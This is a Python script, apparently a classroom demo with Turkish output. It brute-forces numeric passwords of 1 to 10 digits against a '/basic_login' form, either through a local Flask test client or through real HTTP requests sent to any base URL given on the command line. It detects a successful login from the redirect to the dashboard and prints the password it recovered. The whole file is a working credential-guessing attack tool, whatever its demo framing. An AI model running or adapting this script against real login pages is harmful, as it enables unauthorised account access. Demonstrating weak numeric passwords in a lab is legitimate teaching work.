import argparse
import time
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode
from urllib.request import HTTPRedirectHandler, Request, build_opener

DEMO_USER = "brute_demo"
DEFAULT_BASE_URL = "http://127.0.0.1:5001"
MIN_LEN = 1
MAX_LEN = 10
PROGRESS_EVERY = 100


class NoRedirect(HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def generate_numeric_passwords(min_len=MIN_LEN, max_len=MAX_LEN):
    for length in range(min_len, max_len + 1):
        for number in range(10 ** length):
            yield str(number).zfill(length)


def try_login(base_url, username, password):
    login_url = f"{base_url.rstrip('/')}/basic_login"
    body = urlencode({"username": username, "password": password}).encode()
    request = Request(
        login_url,
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    opener = build_opener(NoRedirect)
    try:
        opener.open(request, timeout=5)
        return False
    except HTTPError as error:
        location = error.headers.get("Location", "")
        return error.code == 302 and "/basic_dashboard" in location
    except URLError as error:
        raise RuntimeError(f"Sunucuya bağlanılamadı: {error.reason}") from error


def try_login_local(client, username, password):
    response = client.post(
        "/basic_login",
        data={"username": username, "password": password},
        follow_redirects=False,
    )
    return response.status_code == 302 and "/basic_dashboard" in response.headers.get("Location", "")


def print_progress(attempts, password, start, end="\r"):
    elapsed = max(time.time() - start, 0.001)
    speed = attempts / elapsed
    print(
        f"Denenen: {password:<10} | Deneme: {attempts:,} | Hız: {speed:,.0f}/sn",
        end=end,
        flush=True,
    )


def brute_force_attack(
    username,
    checker,
    target_label,
    min_len=MIN_LEN,
    max_len=MAX_LEN,
    show_all=False,
    progress_every=PROGRESS_EVERY,
):
    print(f"Hedef: {target_label}")
    print(f"Kullanıcı: {username}")
    print(f"Deneme aralığı: {min_len}-{max_len} haneli sayısal şifreler")
    if show_all:
        print("Mod: tüm denemeleri satır satır yazdır")
    else:
        print("Mod: canlı ilerleme satırı")

    start = time.time()
    for attempts, password in enumerate(generate_numeric_passwords(min_len, max_len), start=1):
        if show_all:
            print_progress(attempts, password, start, end="\n")
        elif attempts == 1 or attempts % progress_every == 0:
            print_progress(attempts, password, start)

        if checker(username, password):
            elapsed = time.time() - start
            if not show_all:
                print_progress(attempts, password, start, end="\n")
            print(f"Şifre bulundu: {password}")
            print(f"Deneme sayısı: {attempts}")
            print(f"Süre: {elapsed:.2f} saniye")
            return password

    if not show_all:
        print()
    print("Şifre bulunamadı.")
    return None


def brute_force_local(
    username,
    min_len=MIN_LEN,
    max_len=MAX_LEN,
    show_all=False,
    progress_every=PROGRESS_EVERY,
):
    from app import app

    client = app.test_client()
    return brute_force_attack(
        username,
        lambda user, password: try_login_local(client, user, password),
        "Flask local /basic_login",
        min_len=min_len,
        max_len=max_len,
        show_all=show_all,
        progress_every=progress_every,
    )


def brute_force_http(
    base_url,
    username,
    min_len=MIN_LEN,
    max_len=MAX_LEN,
    show_all=False,
    progress_every=PROGRESS_EVERY,
):
    return brute_force_attack(
        username,
        lambda user, password: try_login(base_url, user, password),
        f"{base_url.rstrip('/')}/basic_login",
        min_len=min_len,
        max_len=max_len,
        show_all=show_all,
        progress_every=progress_every,
    )


def self_test():
    generated = generate_numeric_passwords()
    first_values = [next(generated) for _ in range(12)]
    assert first_values[:10] == list("0123456789")
    assert first_values[10] == "00"
    assert first_values[11] == "01"
    print("Kombinasyon üretimi doğru.")


def parse_args():
    parser = argparse.ArgumentParser(description="Sayısal şifre brute-force demosu")
    parser.add_argument("--username", help=f"Hedef kullanıcı adı, varsayılan: {DEMO_USER}")
    parser.add_argument("--base-url", default=DEFAULT_BASE_URL, help=f"HTTP hedefi, varsayılan: {DEFAULT_BASE_URL}")
    parser.add_argument("--min-len", type=int, default=MIN_LEN, help=f"Minimum şifre uzunluğu, varsayılan: {MIN_LEN}")
    parser.add_argument("--max-len", type=int, default=MAX_LEN, help=f"Maksimum şifre uzunluğu, varsayılan: {MAX_LEN}")
    parser.add_argument("--http", action="store_true", help="Gerçek HTTP isteğiyle /basic_login dene")
    parser.add_argument("--show-all", action="store_true", help="Her denenen şifreyi ayrı satıra yaz")
    parser.add_argument(
        "--progress-every",
        type=int,
        default=PROGRESS_EVERY,
        help="Canlı ilerleme satırını kaç denemede bir güncelle",
    )
    parser.add_argument("--self-test", action="store_true", help="Kombinasyon üretimini test et")
    return parser.parse_args()


def prompt_or_default(label, default):
    try:
        value = input(f"{label} [{default}]: ").strip()
    except EOFError:
        print()
        return default
    return value or default


if __name__ == "__main__":
    args = parse_args()
    if args.self_test:
        self_test()
        raise SystemExit(0)
    if args.min_len < 1 or args.max_len < args.min_len:
        raise SystemExit("Uzunluk aralığı hatalı. Örnek: --min-len 1 --max-len 4")

    username = args.username or prompt_or_default("Kullanıcı adı", DEMO_USER)
    if args.http:
        base_url = args.base_url
        if not args.base_url:
            base_url = prompt_or_default("Site adresi", DEFAULT_BASE_URL)
        brute_force_http(
            base_url,
            username,
            min_len=args.min_len,
            max_len=args.max_len,
            show_all=args.show_all,
            progress_every=args.progress_every,
        )
    else:
        brute_force_local(
            username,
            min_len=args.min_len,
            max_len=args.max_len,
            show_all=args.show_all,
            progress_every=args.progress_every,
        )
